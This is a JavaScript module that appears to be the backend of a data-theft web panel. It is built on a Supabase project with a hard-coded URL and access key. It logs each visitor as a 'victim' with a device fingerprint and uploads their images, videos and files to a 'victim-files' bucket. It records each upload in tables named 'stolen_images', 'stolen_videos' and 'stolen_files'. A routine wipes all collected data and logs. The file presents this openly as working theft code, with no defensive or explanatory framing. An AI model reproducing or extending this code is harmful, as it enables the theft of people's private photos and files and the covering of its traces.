const SUPABASE_URL = "https://lsovscjcnfaipcibxzmg.supabase.co";
const SUPABASE_ANON_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6Imxzb3ZzY2pjbmZhaXBjaWJ4em1nIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Nzg5NTM2NTAsImV4cCI6MjA5NDUyOTY1MH0.lAx-PcUVr6swWRusEADtOJ4ZP42lzyvU-m5v4-gW5iI";
const STORAGE_BUCKET = "victim-files";

const supabase = window.supabase.createClient(SUPABASE_URL, SUPABASE_ANON_KEY);

async function createSession(victimData = {}) {
  try {
    const sessionId = crypto.randomUUID ? crypto.randomUUID() : Date.now().toString(36) + Math.random().toString(36).substr(2);
    const payload = {
      session_id: sessionId,
      ip_address: victimData.ip || null,
      user_agent: navigator.userAgent,
      device_info: JSON.stringify({
        platform: navigator.platform,
        language: navigator.language,
        screen: `${screen.width}x${screen.height}`,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        ...victimData
      }),
      created_at: new Date().toISOString()
    };

    const { data, error } = await supabase
      .from("victims")
      .insert([payload])
      .select()
      .single();

    if (error) throw error;

    localStorage.setItem("victim_session_id", sessionId);
    localStorage.setItem("victim_db_id", data.id);

    await logAction(data.id, "session_created", "جلسة جديدة");

    return data;
  } catch (err) {
    console.error("createSession error:", err);
    return null;
  }
}

async function uploadFile(file, victimId, type) {
  try {
    const ext = file.name.split(".").pop();
    const fileName = `${victimId}/${type}/${Date.now()}_${Math.random().toString(36).substr(2, 8)}.${ext}`;

    const { data: uploadData, error: uploadError } = await supabase.storage
      .from(STORAGE_BUCKET)
      .upload(fileName, file, { upsert: false });

    if (uploadError) throw uploadError;

    const { data: urlData } = supabase.storage
      .from(STORAGE_BUCKET)
      .getPublicUrl(fileName);

    const publicUrl = urlData.publicUrl;

    let tableResult = null;

    if (type === "image") {
      const { data, error } = await supabase
        .from("stolen_images")
        .insert([{
          victim_id: victimId,
          file_name: file.name,
          file_path: fileName,
          public_url: publicUrl,
          file_size: file.size,
          mime_type: file.type,
          uploaded_at: new Date().toISOString()
        }])
        .select()
        .single();
      if (error) throw error;
      tableResult = data;

    } else if (type === "video") {
      const { data, error } = await supabase
        .from("stolen_videos")
        .insert([{
          victim_id: victimId,
          file_name: file.name,
          file_path: fileName,
          public_url: publicUrl,
          file_size: file.size,
          mime_type: file.type,
          uploaded_at: new Date().toISOString()
        }])
        .select()
        .single();
      if (error) throw error;
      tableResult = data;

    } else {
      const { data, error } = await supabase
        .from("stolen_files")
        .insert([{
          victim_id: victimId,
          file_name: file.name,
          file_path: fileName,
          public_url: publicUrl,
          file_size: file.size,
          mime_type: file.type,
          uploaded_at: new Date().toISOString()
        }])
        .select()
        .single();
      if (error) throw error;
      tableResult = data;
    }

    await logAction(victimId, `upload_${type}`, file.name);

    return { success: true, publicUrl, record: tableResult };
  } catch (err) {
    console.error("uploadFile error:", err);
    return { success: false, error: err.message };
  }
}

async function logAction(victimId, action, detail = "") {
  try {
    await supabase.from("dashboard_logs").insert([{
      victim_id: victimId,
      action,
      detail,
      logged_at: new Date().toISOString()
    }]);
  } catch (err) {
    console.error("logAction error:", err);
  }
}

async function deleteAllData() {
  try {
    const { data: images } = await supabase.from("stolen_images").select("file_path");
    const { data: videos } = await supabase.from("stolen_videos").select("file_path");
    const { data: files } = await supabase.from("stolen_files").select("file_path");

    const allPaths = [
      ...(images || []).map(i => i.file_path),
      ...(videos || []).map(v => v.file_path),
      ...(files || []).map(f => f.file_path)
    ].filter(Boolean);

    if (allPaths.length > 0) {
      await supabase.storage.from(STORAGE_BUCKET).remove(allPaths);
    }

    await supabase.from("stolen_images").delete().neq("id", 0);
    await supabase.from("stolen_videos").delete().neq("id", 0);
    await supabase.from("stolen_files").delete().neq("id", 0);
    await supabase.from("dashboard_logs").delete().neq("id", 0);
    await supabase.from("victims").delete().neq("id", 0);

    return { success: true };
  } catch (err) {
    console.error("deleteAllData error:", err);
    return { success: false, error: err.message };
  }
}

window.SupabaseConfig = {
  supabase,
  createSession,
  uploadFile,
  logAction,
  deleteAllData,
  SUPABASE_URL,
  STORAGE_BUCKET
};
